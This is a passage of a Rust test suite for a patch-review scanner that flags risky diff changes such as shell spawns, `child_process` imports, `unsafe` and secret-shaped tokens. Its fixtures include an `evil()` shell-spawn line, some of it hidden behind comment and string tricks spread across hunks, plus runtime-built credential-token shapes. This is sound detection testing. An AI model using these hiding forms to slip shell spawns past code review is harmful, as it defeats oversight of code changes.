                        Match::Tokens(tokens) => tokens.iter().any(|token| match rule.view {
                            View::Code => token_of_0_8_3(&view, token),
                            View::Raw => token_of_0_8_3(&line.text, token),
                        }),
                        Match::Imports(modules) => import_of_0_8_3(&view, &line.text, modules),
                        _ => false,
                    };
                    if hit {
                        found.push((side, rule.signal, number));
                    }
                }
            }
        }
        found
    }

    /// Whether a JavaScript line loads one of `modules` as release 0.8.3's import rule read it,
    /// written out here (not asked of [`imports_module`]) from lane UNI-2's measurement of the
    /// published 0.8.3 binary on 30 forms ([`the_reference_reads_imports_as_0_8_3_did`]): a
    /// keyword `require`, `import` or `from` in the code view `view` with no ASCII name byte, `.`
    /// or `$` before it (but `module.` before `require`) and no name byte after it; not an
    /// `import` after `typeof`, nor a keyword in a statement that begins `import type ` or
    /// `export type `; then blanks and `(` (a `require` needs one `(`), a quote in the view, and the
    /// specifier read from the raw line `raw` up to the same quote, `node:` taken off, equal to a
    /// module.
    fn import_of_0_8_3(view: &str, raw: &str, modules: &[&str]) -> bool {
        let v = view.as_bytes();
        ["require", "import", "from"].iter().any(|keyword| {
            view.match_indices(keyword).any(|(at, _)| {
                let before = &view[..at];
                let free = at == 0
                    || !(v[at - 1].is_ascii_alphanumeric() || b"_.$".contains(&v[at - 1]))
                    || (*keyword == "require" && before.ends_with("module."));
                let end = at + keyword.len();
                if !free
                    || v.get(end)
                        .is_some_and(|b| b.is_ascii_alphanumeric() || *b == b'_')
                    || (*keyword == "import" && before.trim_end().ends_with("typeof"))
                {
                    return false;
                }
                let head = before.rfind(';').map_or(before, |semi| &before[semi + 1..]);
                let head = head.trim_start();
                if head.starts_with("import type ") || head.starts_with("export type ") {
                    return false;
                }
                let gap = v[end..]
                    .iter()
                    .take_while(|b| b.is_ascii_whitespace() || **b == b'(')
                    .count();
                if *keyword == "require" && !v[end..end + gap].contains(&b'(') {
                    return false;
                }
                let q = end + gap;
                let Some(&quote) = v.get(q).filter(|b| matches!(b, b'"' | b'\'' | b'`')) else {
                    return false;
                };
                let Some(rest) = raw.get(q + 1..) else {
                    return false;
                };
                let Some(close) = rest.find(char::from(quote)) else {
                    return false;
                };
                let name = &rest[..close];
                modules.contains(&name.strip_prefix("node:").unwrap_or(name))
            })
        })
    }

    /// Release 0.8.3's import rule as the reference reads it ([`import_of_0_8_3`]) gives the
    /// published 0.8.3 binary's answers on lane UNI-2's 30 measured forms (`--stdin-patch --rank
    /// --json`, one added line of a modified `src/a.js`, `process_spawn` on line 2 or nothing;
    /// the base `099d4afe` and the lane's build gave the same answers), and the reference as a
    /// whole ([`tokens_of_0_8_3`], token and import rules together) gives them too.
    #[test]
    fn the_reference_reads_imports_as_0_8_3_did() {
        let bt = '`';
        let template = format!("const cp = require({bt}child_process{bt});");
        let forms: [(&str, bool); 30] = [
            ("const cp = require(\"child_process\");", true),
            ("const cp = module.require(\"child_process\");", true),
            ("const cp = require (\"child_process\");", true),
            (template.as_str(), true),
            ("const cp = await import(\"child_process\");", true),
            ("const t = typeof require(\"child_process\");", true),
            ("import cp from \"node:child_process\";", true),
            ("require(\"fs\"); // child_process", false),
            ("import type {A} from \"child_process\";", false),
            ("x = foo.require(\"child_process\");", false),
            ("let s = \"child_process\"; import x from \"y\";", false),
            ("import { exec } from 'child_process';", true),
            ("export { exec } from \"child_process\";", true),
            ("type T = typeof import(\"child_process\");", false),
            ("const cp = require(\"child_process_x\");", false),
            ("const cp = require( ( \"child_process\"));", true),
            ("const cp = require\"child_process\";", true),
            ("export type {A} from \"child_process\";", false),
            ("import cp from\"child_process\";", true),
            ("const cp = $require(\"child_process\");", false),
            ("const cp = _require(\"child_process\");", false),
            ("import(\"child_process\").then(f);", true),
            (
                "const a = require(\"x\"); const b = require(\"child_process\");",
                true,
            ),
            (
                "import type A from \"y\"; import cp from \"child_process\";",
                true,
            ),
            ("const cp = require(\"node:child_process\");", true),
            ("const cp = requirex(\"child_process\");", false),
            ("const cp = require(\"child_process\" );", true),
            ("const cp = require('child_process');", true),
            ("from \"child_process\"", true),
            ("const cp = require(name, \"child_process\");", false),
        ];
        for (line, by_0_8_3) in forms {
            let file = added("src/a.js", &[line]);
            let kind = FileKind::of(&file);
            let found = tokens_of_0_8_3(&file.patch_twin.hunks[0], &kind);
            assert_eq!(
                found.contains(&(Side::New, S::ProcessSpawn, 2)),
                by_0_8_3,
                "the reference's reading of 0.8.3's imports, against the 0.8.3 binary: {line}"
            );
        }
    }

    /// Whether `token` (a rule's token, with its `*` or `$` form) stands in `view` as release
    /// 0.8.3 read it, with ASCII boundaries: written out here, not asked of [`token_in`].
    fn token_of_0_8_3(view: &str, token: &str) -> bool {
        let (word, prefix, statement) = if let Some(word) = token.strip_suffix('*') {
            (word, true, false)
        } else if let Some(word) = token.strip_suffix('$') {
            (word, false, true)
        } else {
            (token, false, false)
        };
        let bytes = view.as_bytes();
        let ends_in_name = word.ends_with(|c: char| c.is_ascii_alphanumeric() || c == '_');
        view.match_indices(word).any(|(at, _)| {
            let end = at + word.len();
            let before = at == 0 || !is_boundary_blocker(bytes[at - 1]);
            let after = if statement {
                view[end..]
                    .trim_start_matches(|c: char| c.is_ascii_whitespace())
                    .bytes()
                    .next()
                    .is_none_or(|b| b",;#".contains(&b))
            } else {
                prefix || !ends_in_name || bytes.get(end).is_none_or(|b| !is_ident(*b))
            };
            before && after
        })
    }

    /// Whether the token `unsafe` stands in `view` (a view of release 0.8.3) as that release read
    /// it, with ASCII boundaries, but for the third listed floor exception (KI-368): an
    /// occurrence that a Rust name goes on past ASCII before or after (a character of
    /// `XID_Continue` past ASCII, [`continues_rust_name`](crate::lexical::continues_rust_name))
    /// is part of that name.
    fn unsafe_of_0_8_3(view: &str) -> bool {
        let bytes = view.as_bytes();
        let continued = |c: Option<char>| {
            c.is_some_and(|c| !c.is_ascii() && crate::lexical::continues_rust_name(c))
        };
        view.match_indices("unsafe").any(|(at, word)| {
            let end = at + word.len();
            let ascii = (at == 0 || !is_boundary_blocker(bytes[at - 1]))
                && bytes.get(end).is_none_or(|b| !is_ident(*b));
            ascii
                && !continued(view[..at].chars().next_back())
                && !continued(view[end..].chars().next())
        })
    }

    /// The list 0.8.3 would print for `file`: what its reading alone finds in each hunk
    /// ([`found_by_0_8_3`]), in the order of the file, cut at the bound.
    fn listed_by_0_8_3(file: &ReviewFile) -> Vec<Found> {
        let kind = FileKind::of(file);
        file.patch_twin
            .hunks
            .iter()
            .flat_map(|hunk| found_by_0_8_3(hunk, &kind))
            .map(|(side, signal, line)| (signal, side, line))
            .take(MAX_EVIDENCE_PER_FILE)
            .collect()
    }

    /// What the bounded list of `file` must hold, whatever further readings find: every item
    /// 0.8.3 would list; as many items as the bound allows; in the order of the file; and it
    /// says so when there is more. Returns whether the list is cut, and how many of the items
    /// 0.8.3 would list a cut after the first 32 items of all readings would have dropped.
    fn bounded_list_holds(file: &ReviewFile, text: &str) -> (bool, usize) {
        let all = file_evidence(file);
        let ranked = crate::rank::RankedFile::scored(file);
        let found = |e: &Evidence| (e.signal, e.side, e.line);
        let listed: Vec<Found> = ranked.evidence.iter().map(found).collect();
        let by_0_8_3 = listed_by_0_8_3(file);
        for item in &by_0_8_3 {
            // The patch's length only: a generated patch can hold a token's shape (KI-364).
            assert!(
                listed.contains(item),
                "0.8.3 lists {item:?} (a generated patch of {} bytes)",
                text.len()
            );
        }
        assert_eq!(
            listed.len(),
            all.len().min(MAX_EVIDENCE_PER_FILE),
            "a generated patch of {} bytes",
            text.len()
        );
        assert_eq!(ranked.evidence_truncated, all.len() > MAX_EVIDENCE_PER_FILE);
        let mut rest = all.iter();
        for item in &ranked.evidence {
            assert!(
                rest.any(|e| e == item),
                "not in the order of the file (a generated patch of {} bytes)",
                text.len()
            );
        }
        let first: Vec<Found> = all.iter().take(MAX_EVIDENCE_PER_FILE).map(found).collect();
        let dropped = by_0_8_3.iter().filter(|item| !first.contains(item)).count();
        (ranked.evidence_truncated, dropped)
    }

    /// At the bound of 32 the list still holds what 0.8.3 listed. For generated Rust files of
    /// 40 to 120 changed lines, heavy with rule tokens and with the pieces the readings
    /// disagree about (as a new file, as added lines and as removed lines): the list 0.8.3
    /// would print, which is its reading alone cut at 32, is contained in the list printed;
    /// the list is as long as the bound allows and in the order of the file; and an item is
    /// marked released exactly when the reading of 0.8.3 alone finds it. Many of these lists
    /// are cut, and in many a cut after the first 32 items of all readings would have dropped
    /// an item 0.8.3 listed.
    ///
    /// Four lines in ten hold a token form: 0.8.3's own (`AKIA`), two of the seven 0.10.0
    /// added and one of the six of 0.11.2, each built here at run time. What 0.8.3 lists and
    /// finds is read with its own eleven forms ([`found_by_0_8_3`]), not the product's table.
    /// Until KI-337 the lines held no token and the reference asked the product's own secret
    /// reading, so this test agreed with the eighteen-form attribution that let 31 or 32
    /// earlier 0.10.0 tokens push out what 0.8.3 listed; in many of these files that
    /// attribution would push one out (`contested`, a guard that the generator makes such
    /// files: it is counted from the product's marks, so it is not the property check, which
    /// is `bounded_list_holds`).
    ///
    /// The reference cannot mark as 0.8.3's a `secret_like` or `unsafe_added` item that 0.8.3's
    /// own forms, or the token `unsafe` in 0.8.3's own view, do not find; it filters the
    /// product's reading of 0.8.3 and cannot add an item that reading loses, so for no signal
    /// does it hold the property against such a loss. One line in ten is `r#unsafeunsafe`, a
    /// raw identifier that only begins `r#unsafe` (KI-360): until package RAW-UNSAFE it was a
    /// false `unsafe_added` marked as 0.8.3's, and 32 of them pushed out an item 0.8.3 listed.
    /// One line in ten holds names that go on past ASCII before and after `unsafe` (`xéunsafe`,
    /// `unsafeλ`; KI-368, the third listed floor exception): until lane UNI each was a false
    /// `unsafe_added` marked as 0.8.3's.
    #[test]
    fn the_bounded_list_holds_every_item_0_8_3_listed() {
        use std::fmt::Write as _;
        const ATOMS: [&str; 14] = [
            "unsafe { g() }",
            "std::process::Command::new(\"sh\")",
            "reqwest::blocking::get(u)",
            "#[test]",
            "/* /* */ // */ ",
            "('\\x41','\"', \"/*\"); ",
            "/*",
            "*/",
            "\"",
            "'",
            "x",
            " ",
            "// */",
            "crates/*/*/Cargo.toml",
        ];
        let mut seed = 0x1234_5678_9ABC_DEF1_u64;
        let mut next = move |below: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            usize::try_from(seed % (below as u64)).unwrap()
        };
        // A rule token, a raw identifier that only begins `r#unsafe` (KI-360), names going on
        // past ASCII into `unsafe` (KI-368), or a token form: 0.8.3's, two of 0.10.0's, one of
        // 0.11.2's.
        let mut tokens: Vec<String> = ATOMS[..4].iter().map(|t| (*t).to_owned()).collect();
        tokens.push("r#unsafeunsafe".to_owned());
        tokens.push("let x\u{e9}unsafe = unsafe\u{3bb};".to_owned());
        tokens.extend([
            format!("k = \"{}{}{}\";", "AK", "IA", "Q".repeat(16)),
            format!("k = \"{}{}{}\";", "glp", "at-", "q".repeat(20)),
            format!("k = \"{}{}{}\";", "github", "_pat_", "q".repeat(82)),
            format!("k = \"{}{}{}\";", "np", "m_", "q".repeat(36)),
        ]);
        let (mut cut, mut would_drop, mut contested) = (0, 0, 0);
        for case in 0..400 {
            let count = 40 + next(81);
            let sign = if case % 3 == 2 { '-' } else { '+' };
            let mut body = String::new();
            for _ in 0..count {
                // Mostly a rule token alone; often behind the nested comment, which hides
                // it from the reading of 0.8.3 only; now and then one of the other pieces.
                let before = match next(40) {
                    0 => ATOMS[5],
                    1 => ATOMS[6 + next(8)],
                    2..=11 => ATOMS[4],
                    _ => "",
                };
                let _ = writeln!(body, "{sign}{before}{}", tokens[next(tokens.len())]);
            }
            let text = match case % 3 {
                0 => format!("--- /dev/null\n+++ b/src/x.rs\n@@ -0,0 +1,{count} @@\n{body}"),
                1 => format!(
                    "--- a/src/x.rs\n+++ b/src/x.rs\n@@ -1,1 +1,{} @@\n x\n{body}",
                    count + 1
                ),
                _ => format!(
                    "--- a/src/x.rs\n+++ b/src/x.rs\n@@ -1,{} +1,1 @@\n x\n{body}",
                    count + 1
                ),
            };
            let file = parse(&text).unwrap().remove(0);
            let (is_cut, dropped) = bounded_list_holds(&file, &text);
            cut += usize::from(is_cut);
            would_drop += usize::from(dropped > 0);
            // An item is released exactly when the reading of 0.8.3 alone finds it.
            let kind = FileKind::of(&file);
            let hunk = &file.patch_twin.hunks[0];
            let alone = found_by_0_8_3(hunk, &kind);
            let (items, marks) = file_evidence_marked(&file, Share::Own);
            assert_eq!(marks, file_evidence_released(&file));
            for (item, released) in items.iter().zip(&marks) {
                assert_eq!(
                    *released,
                    alone.contains(&(item.side, item.signal, item.line)),
                    "{item:?} is marked released exactly when 0.8.3 alone finds it (a generated \
                     patch of {} bytes)",
                    text.len()
                );
            }
            // Would the eighteen forms of 0.11.1's table, as the attribution, have pushed out
            // an item 0.8.3 listed? (32 or more items before it that 0.8.3 found or that hold
            // a form of 0.10.0.)
            let listed = listed_by_0_8_3(&file);
            let of_0_10_0 = |item: &Evidence| {
                item.signal == S::SecretLike
                    && hunk.lines.iter().any(|line| {
                        line.new_line == Some(item.line)
                            && line.kind == PatchLineKind::Added
                            && ADDED_SECRETS.iter().any(|f| added_secret(&line.text, *f))
                    })
            };
            let mut before = 0;
            for (item, released) in items.iter().zip(&marks) {
                if before >= MAX_EVIDENCE_PER_FILE
                    && listed.contains(&(item.signal, item.side, item.line))
                {
                    contested += 1;
                    break;
                }
                before += usize::from(*released || of_0_10_0(item));
            }
        }
        assert!(
            cut > 100 && would_drop > 30 && contested > 20,
            "{cut} lists cut, {would_drop} where a plain cut would have dropped an item of 0.8.3, \
             {contested} where the attribution by 0.11.1's eighteen forms would have"
        );
    }

    /// `'r#r"\"` is read by each reading as its editions read it, and the rules read both: the
    /// text written for editions 2015 and 2018 is found by the reading of 0.8.3 (as 0.8.3
    /// found it), the text written for 2021 and 2024 by the lexer reading (0.8.3 missed it).
    #[test]
    fn a_raw_lifetime_before_a_string_hides_nothing_in_any_edition() {
        for (line, by_legacy, by_lexer) in [
            (
                r#"m!('r#r"\"); let s = std::process::Command::new("sh").status(); m!("");"#,
                true,
                false,
            ),
            (
                r#"m!('r#r"\" /* "); let s = std::process::Command::new("sh").status(); m!(" */ ");"#,
                false,
                true,
            ),
        ] {
            let file = added("src/x.rs", &[line]);
            assert_eq!(signals(&file), [S::ProcessSpawn], "{line}");
            let kind = FileKind::of(&file);
            let rules: Vec<&Rule> = RELEASED_RULES
                .iter()
                .filter(|r| kind.admits(r.scope))
                .collect();
            let hunk = &file.patch_twin.hunks[0];
            for (views_of, finds) in [(Asked::Released, by_legacy), (Asked::Lexer, by_lexer)] {
                let found = hunk_matches_in(hunk, kind.language, &rules, views_of);
                assert_eq!(!found.is_empty(), finds, "{line}");
            }
        }
    }

    /// No answer is lower than 0.8.3's, by construction, and this holds the construction: for
    /// Rust text of every shape a hunk can have, what the rules find is what the reading of
    /// 0.8.3 finds together with what the lexer reading finds, each read alone. Nothing the
    /// first finds is missing, and nothing is found that neither finds (their bytes are never
    /// mixed into a view of their own). The reading of 0.8.3 is the shared scanner's, whose
    /// code is the released code (`lexical.rs` differs from the release by added lines only),
    /// and it carries a state the other reading never touches. A file's score adds a weight of
    /// at least 1 for each signal found, so it is never lower either.
    ///
    /// The text is made from the pieces the two readings disagree about (quotes, comment
    /// openers and closers, character literals with long escapes, raw strings and prefixes)
    /// with rule tokens between them, as a new file, as added lines below a context line, as
    /// removed lines, and as a mix of context, added and removed lines, on a source path and
    /// on `build.rs`. Other languages have one reading, which is `code_view` itself.
    #[test]
    fn rust_items_are_those_of_0_8_3_and_those_of_the_lexer_reading() {
        const ATOMS: [&str; 42] = [
            "unsafe { g() }",
            "std::process::Command::new(\"sh\")",
            "reqwest::blocking::get(u)",
            "#[test]",
            "fn t() {}",
            "/*",
            "*/",
            "//",
            "\"",
            "'",
            "'\\x41'",
            "'\"'",
            "'\\u{1F600}'",
            "'é'",
            "r\"",
            "r#\"",
            "\"#",
            "b'",
            "b\"",
            "'r#r",
            "k#r",
            "cr\"",
            "\\",
            "\\\"",
            "crates/*/*/Cargo.toml",
            " ",
            " ",
            "x",
            ";",
            "1e",
            "#",
            "/",
            "*",
            "'a",
            "'\\''",
            "/* /* */",
            "// */",
            "\"/*\"",
            "'\\t\"%s\\n'",
            "é",
            "/* /* */ // */ ",
            "('\\x41','\"', \"/*\"); ",
        ];
        let mut seed = 0x9E37_79B9_7F4A_7C15_u64;
        let mut next = move |below: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            usize::try_from(seed % (below as u64)).unwrap()
        };
        assert!(S::ALL.iter().all(|signal| signal.weight() >= 1));
        let (mut only_legacy, mut only_lexer, mut items_seen) = (0, 0, 0);
        for case in 0..4000 {
            let lines: Vec<String> = (0..=next(8))
                .map(|_| (0..=next(6)).map(|_| ATOMS[next(ATOMS.len())]).collect())
                .collect();
            let path = if case % 5 == 0 {
                "build.rs"
            } else {
                "src/x.rs"
            };
            let (mut old, mut new, mut body) = (0, 0, String::new());
            for line in &lines {
                let sign = match case % 4 {
                    0 | 1 => '+',
                    2 => '-',
                    _ => [' ', '+', '-'][next(3)],
                };
                old += u32::from(sign != '+');
                new += u32::from(sign != '-');
                body.push(sign);
                body.push_str(line);
                body.push('\n');
            }
            let text = match case % 4 {
                0 => format!("--- /dev/null\n+++ b/{path}\n@@ -0,0 +1,{new} @@\n{body}"),
                1 | 2 => format!(
                    "--- a/{path}\n+++ b/{path}\n@@ -1,{} +1,{} @@\n x\n{body}",
                    old + 1,
                    new + 1
                ),
                _ => format!("--- a/{path}\n+++ b/{path}\n@@ -7,{old} +7,{new} @@\n{body}"),
            };
            let Ok(mut files) = parse(&text) else {
                continue; // a mix with no changed line is no patch
            };
            let file = files.remove(0);
            let kind = FileKind::of(&file);
            assert_eq!(kind.language, Some(Language::Rust));
            let rules: Vec<&Rule> = RELEASED_RULES
                .iter()
                .filter(|r| kind.admits(r.scope))
                .collect();
            let hunk = &file.patch_twin.hunks[0];
            let all = hunk_matches_in(hunk, kind.language, &rules, Asked::All);
            let legacy = hunk_matches_in(hunk, kind.language, &rules, Asked::Released);
            let lexer = hunk_matches_in(hunk, kind.language, &rules, Asked::Lexer);
            for item in &legacy {
                assert!(all.contains(item), "0.8.3 finds {item:?}:\n{text}");
            }
            for item in &all {
                assert!(
                    legacy.contains(item) || lexer.contains(item),
                    "neither reading finds {item:?}:\n{text}"
                );
            }
            for item in &lexer {
                assert!(
                    all.contains(item),
                    "the lexer reading finds {item:?}:\n{text}"
                );
            }
            assert_eq!(hunk_matches(hunk, kind.language, &rules), all);
            items_seen += all.len();
            only_legacy += usize::from(legacy.iter().any(|item| !lexer.contains(item)));
            only_lexer += usize::from(lexer.iter().any(|item| !legacy.contains(item)));
        }
        // The generator bites: many items, and many hunks in which one reading finds what the
        // other does not, in each direction.
        assert!(
            items_seen > 2000 && only_legacy > 100 && only_lexer > 100,
            "{items_seen} items, {only_legacy} hunks only 0.8.3 reads, {only_lexer} only the lexer"
        );
        // Every other language has one reading, the shared scanner's.
        for language in [
            Language::Python,
            Language::JavaScript,
            Language::Go,
            Language::Shell,
            Language::Yaml,
        ] {
            let (mut readings, mut state) = (Readings::default(), ScanState::default());
            for _ in 0..500 {
                let line: String = (0..=next(6)).map(|_| ATOMS[next(ATOMS.len())]).collect();
                assert_eq!(
                    code_views(language, &line, &mut readings),
                    [code_view(language, &line, &mut state)],
                    "{language:?}: {line}"
                );
            }
        }
    }

    /// The items of a patch as the tests of hunks compare them.
    fn items(patch: &str) -> Vec<Found> {
        let file = parse(patch).unwrap().remove(0);
        file_evidence(&file)
            .iter()
            .map(|e| (e.signal, e.side, e.line))
            .collect()
    }

    /// The evidence the reading of release 0.8.4 alone finds in `file`, read with `share`
    /// ([`HunkLabels`], by the rules of that release): `file_evidence` as that release had it.
    /// Since the merge with the integrity signals a file's evidence is this and what their
    /// readings add, so the tests that state what the reading of 0.8.4 finds compare with this,
    /// and the evidence of the file is held to hold all of it.
    fn released_evidence(file: &ReviewFile, share: Share) -> Vec<Evidence> {
        let mut labels = HunkLabels::sharing(file, share);
        let mut out = Vec::new();
        for (index, hunk) in file.patch_twin.hunks.iter().enumerate() {
            for (side, signal, line, released) in labels.matches(index) {
                out.push(Evidence {
                    signal,
                    basis: Basis::Lexical,
                    hunk: hunk.id,
                    address: hunk.address(&file.path),
                    side,
                    line,
                    test_likely: false,
                    released,
                    read_now: false,
                    panic_forms: if signal == S::PanicPathAdded {
                        PanicForms::Call
                    } else {
                        PanicForms::None
                    },
                });
            }
        }
        let all = file_evidence_marked(file, share).0;
        for item in &out {
            assert!(
                all.iter().any(|e| (e.hunk, e.side, e.signal, e.line)
                    == (item.hunk, item.side, item.signal, item.line)),
                "the file's evidence lacks an item of the reading of 0.8.4: {item:?}"
            );
        }
        out
    }

    /// [`items`] of the reading of release 0.8.4 alone ([`released_evidence`]).
    fn released_items(patch: &str) -> Vec<Found> {
        let file = parse(patch).unwrap().remove(0);
        released_evidence(&file, Share::Own)
            .iter()
            .map(|e| (e.signal, e.side, e.line))
            .collect()
    }

    /// A file the patch creates is one text, however many hunks it is written in: what one
    /// hunk leaves open (a block comment here, one deep and two deep) is open in the next.
    /// Read alone, the second hunk is a line comment and nothing else, which is how 0.8.3 and
    /// every release before it read it (the published v0.8.3 binary: score 4, no evidence, for
    /// each of the split forms below).
    ///
    /// What plain `git apply` (2.56.0, `--check -v` and then applied, in scratch repositories)
    /// does with a creation written in several hunks:
    /// - `@@ -0,0 +1,2 @@` then `@@ -2,0 +3,2 @@`: accepted, the lines in patch order.
    /// - a second hunk `@@ -9,0 +3,2 @@`, `@@ -2,0 +1,2 @@` or `@@ -9,0 +9,2 @@`: accepted
    ///   ("Hunk #2 succeeded at 3"), the same file. Its numbers do not place it: a hunk with no
    ///   context after its last line must end the file as it then is, so each is appended.
    /// - a second hunk `@@ -0,0 +3,2 @@` or `@@ -1,0 +3,2 @@`: refused (it would also have to
    ///   begin the file). A hunk with a context line: refused ("new file depends on old
    ///   contents"). Three hunks `-0,0`, `-2,0`, `-3,0`: accepted, in order.
    ///
    /// So every hunk of a creation only adds, and each follows the one before.
    #[test]
    fn the_hunks_of_a_created_file_are_read_as_one_text() {
        let spawn = "pub fn evil() { std::process::Command::new(\"sh\").status().ok(); }";
        let head = "--- /dev/null\n+++ b/src/evil.rs\n";
        for (opener, closer) in [
            ("/*", "// */"),
            ("/* /*", " */ // */"),
            ("const S: &str = \"", "// \";"),
            ("const S: &str = r#\"", "// \"#;"),
        ] {
            let joined = format!(
                "{head}@@ -0,0 +1,4 @@\n+//! Helpers.\n+{opener}\n+{closer} {spawn}\n+pub fn k() {{}}\n"
            );
            let found = [(S::ProcessSpawn, Side::New, 3)];
            assert_eq!(items(&joined), found, "{joined}");
            // Numbered after the first hunk, the second is placed by Git at the end: refused.
            for second in ["-0,0 +3,2", "-2,0 +3,2", "-9,0 +3,2"] {
                let split = format!(
                    "{head}@@ -0,0 +1,2 @@\n+//! Helpers.\n+{opener}\n@@ {second} @@\n+{closer} {spawn}\n+pub fn k() {{}}\n"
                );
                if second != "-0,0 +3,2" {
                    assert!(placed_elsewhere(&split), "{split}");
                    continue;
                }
                assert_eq!(items(&split), found, "{split}");
                // Read alone, as before, the second hunk shows nothing.
                let file = parse(&split).unwrap().remove(0);
                let kind = FileKind::of(&file);
                let rules: Vec<&Rule> = RELEASED_RULES
                    .iter()
                    .filter(|r| kind.admits(r.scope))
                    .collect();
                assert_eq!(
                    hunk_matches(&file.patch_twin.hunks[1], kind.language, &rules),
                    [],
                    "{split}"
                );
            }
        }
        // Three hunks, with a hunk between the opener and the closer that changes nothing.
        let three = format!(
            "{head}@@ -0,0 +1,1 @@\n+/*\n@@ -0,0 +2,1 @@\n+words\n@@ -0,0 +3,1 @@\n+// */ {spawn}\n"
        );
        assert_eq!(items(&three), [(S::ProcessSpawn, Side::New, 3)]);
        // Other languages have the same boundary and the same rule.
        let script = "--- /dev/null\n+++ b/web/run.js\n@@ -0,0 +1,1 @@\n+/*\n@@ -0,0 +2,1 @@\n\
                      +// */ const cp = require(\"child_process\");\n";
        assert_eq!(items(script), [(S::ProcessSpawn, Side::New, 2)]);
    }

    /// With a line of the file between two hunks that the patch does not show, the second
    /// starts as code, as it always has: what the unseen line holds is not known (it may close
    /// the comment). Each form below is read as 0.8.3 read it, with no item.
    ///
    /// `git apply` (2.56.0) on the twelve-line file: `@@ -1,2 +1,3 @@` then `@@ -4,1 +5,2 @@`
    /// is accepted and line 3 of the file stands between the hunks. (A hunk that only adds is
    /// a different matter: Git appends it, and the next test holds that.)
    #[test]
    fn a_hunk_with_an_unseen_line_before_it_starts_as_code() {
        let spawn = "pub fn evil() { std::process::Command::new(\"sh\").status().ok(); }";
        let head = "--- a/src/f.rs\n+++ b/src/f.rs\n";
        for second in [
            // one unseen line
            format!("@@ -4,1 +5,2 @@\n+// */ {spawn}\n pub fn d() {{}}\n"),
            // an overlap, which Git refuses
            format!("@@ -2,2 +3,3 @@\n pub fn b() {{}}\n+// */ {spawn}\n pub fn c() {{}}\n"),
        ] {
            let patch =
                format!("{head}@@ -1,2 +1,3 @@\n pub fn a() {{}}\n+/*\n pub fn b() {{}}\n{second}");
            assert_eq!(released_items(&patch), [], "{patch}");
            // Since the merge with the integrity signals: a hunk that is not the top of its
            // file is also read from inside a block comment, and there `// */` closes it and
            // the call is code. (Was `items(&patch) == []`, the reading of 0.8.4 alone.)
            let at = if second.starts_with("@@ -4") { 5 } else { 4 };
            assert_eq!(items(&patch), [(S::ProcessSpawn, Side::New, at)], "{patch}");
        }
    }

    /// The items of a patch's one file when each hunk is read alone: what the reading of 0.8.3
    /// and the lexer reading find from a start as code.
    /// The parser refuses the patch: a hunk `git apply` places elsewhere than its header says.
    fn placed_elsewhere(patch: &str) -> bool {
        matches!(
            parse(patch),
            Err(deep_diff_forge_patch::PatchParseError::HunkPlacedElsewhere { .. })
        )
    }

    fn items_of_hunks_alone(patch: &str) -> Vec<Found> {
        let file = parse(patch).unwrap().remove(0);
        let kind = FileKind::of(&file);
        let rules: Vec<&Rule> = RELEASED_RULES
            .iter()
            .filter(|r| kind.admits(r.scope))
            .collect();
        file.patch_twin
            .hunks
            .iter()
            .flat_map(|hunk| hunk_matches(hunk, kind.language, &rules))
            .map(|(side, signal, line)| (signal, side, line))
            .collect()
    }

    /// The pieces of the lines of [`no_hunk_of_a_file_has_fewer_items_than_read_alone`].
    const RUN_ATOMS: [&str; 18] = [
        "unsafe { g() }",
        "std::process::Command::new(\"sh\")",
        "/*",
        "*/",
        "//",
        "\"",
        "'\"'",
        "r#\"",
        "\"#",
        " ",
        "x",
        "/* /* */",
        "// */",
        "\"/*\"",
        "#[test]",
        "'\\x41'",
        "// */ unsafe { g() }",
        "\"; unsafe { g() }",
    ];

    /// A carried reading is one more reading and replaces none: for hunks made from the pieces
    /// the readings disagree about, every item a hunk has when it is read alone (which is what
    /// 0.8.3 and the lexer reading find from a start as code, the whole answer before hunks
    /// were joined) is an item of the file, and the per-hunk labels, asked in order, backwards
    /// and one at a time, are the file's. The hunks are a created file cut into hunks, added
    /// lines between two lines of an existing file, and an existing file's hunks of every form
    /// with any numbers (added lines only, a line and added lines, context on both sides, a
    /// last line removed), in a file the patch creates and in one that exists. A created file cut into
    /// hunks has every item its lexer reading has as one hunk.
    #[test]
    fn no_hunk_of_a_file_has_fewer_items_than_read_alone() {
        use std::fmt::Write as _;
        let mut seed = 0x2545_F491_4F6C_DD1D_u64;
        let mut next = move |below: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            usize::try_from(seed % (below as u64)).unwrap()
        };
        let (mut more, mut runs, mut read) = (0, 0, 0);
        for case in 0..4500 {
            let lines: Vec<String> = (0..=1 + next(7))
                .map(|_| {
                    (0..=next(4))
                        .map(|_| RUN_ATOMS[next(RUN_ATOMS.len())])
                        .collect()
                })
                .collect();
            let created = case % 3 == 0;
            let any_form = case % 3 == 2;
            // Cut the lines into hunks: a creation; added lines between lines 5 and 6 of an
            // existing file (with context on both sides: the parser refuses a hunk with none,
            // or one with no trailing context before another); or hunks of every form at any
            // old position, of which the parser reads those Git places where they say.
            let (mut text, mut at, mut joined) = (String::new(), 0, String::new());
            while at < lines.len() {
                let take = 1 + next(lines.len() - at);
                // A creation's hunks are numbered from line 0, the only form the parser reads.
                let (old, new) = if created { (0, at + 1) } else { (5, at + 6) };
                let plain = if created { 0 } else { 2 };
                let form = if any_form { next(4) } else { plain };
                let (old, new) = if any_form {
                    (1 + next(30), 100 * at + 1)
                } else {
                    (old, new)
                };
                let before = RUN_ATOMS[next(RUN_ATOMS.len())];
                match form {
                    0 => {
                        let _ = writeln!(text, "@@ -{old},0 +{new},{take} @@");
                    }
                    1 => {
                        let _ = writeln!(text, "@@ -{old},1 +{new},{} @@\n {before}", take + 1);
                    }
                    _ => {
                        let _ =
                            writeln!(text, "@@ -{old},2 +{new},{} @@\n {before}", take + 4 - form);
                    }
                }
                for line in &lines[at..at + take] {
                    let _ = writeln!(text, "+{line}");
                    let _ = writeln!(joined, "+{line}");
                }
                match form {
                    2 => text.push_str(" after\n"),
                    3 => text.push_str("-gone\n"),
                    _ => {}
                }
                at += take;
            }
            let head = if created {
                "--- /dev/null\n+++ b/src/x.rs\n"
            } else {
                "--- a/src/x.rs\n+++ b/src/x.rs\n"
            };
            let patch = format!("{head}{text}");
            if !created && placed_elsewhere(&patch) {
                continue;
            }
            let file = parse(&patch).unwrap().remove(0);
            read += 1;
            let gaining = hunks_with_more_than_alone(&file, &text);
            // Only the hunks of a creation go on from one another.
            assert!(created || gaining == 0, "a file that exists:\n{text}");
            more += gaining;
            let kind = FileKind::of(&file);
